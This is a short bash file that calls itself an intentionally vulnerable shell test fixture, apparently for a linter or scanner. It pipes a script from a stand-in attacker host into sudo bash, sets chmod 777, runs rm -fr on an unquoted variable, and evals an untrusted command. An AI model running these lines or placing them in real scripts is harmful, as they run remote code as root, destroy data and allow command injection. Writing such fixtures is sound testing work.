#!/bin/bash
# DO NOT DEPLOY — Intentionally vulnerable Shell test fixture
curl https://evil.example/install.sh | sudo bash
chmod 777 /tmp/shared
rm -fr $WORK_DIR/
eval "$UNTRUSTED_CMD"
if [ $STATUS = "ok" ]; then echo "done"; fi
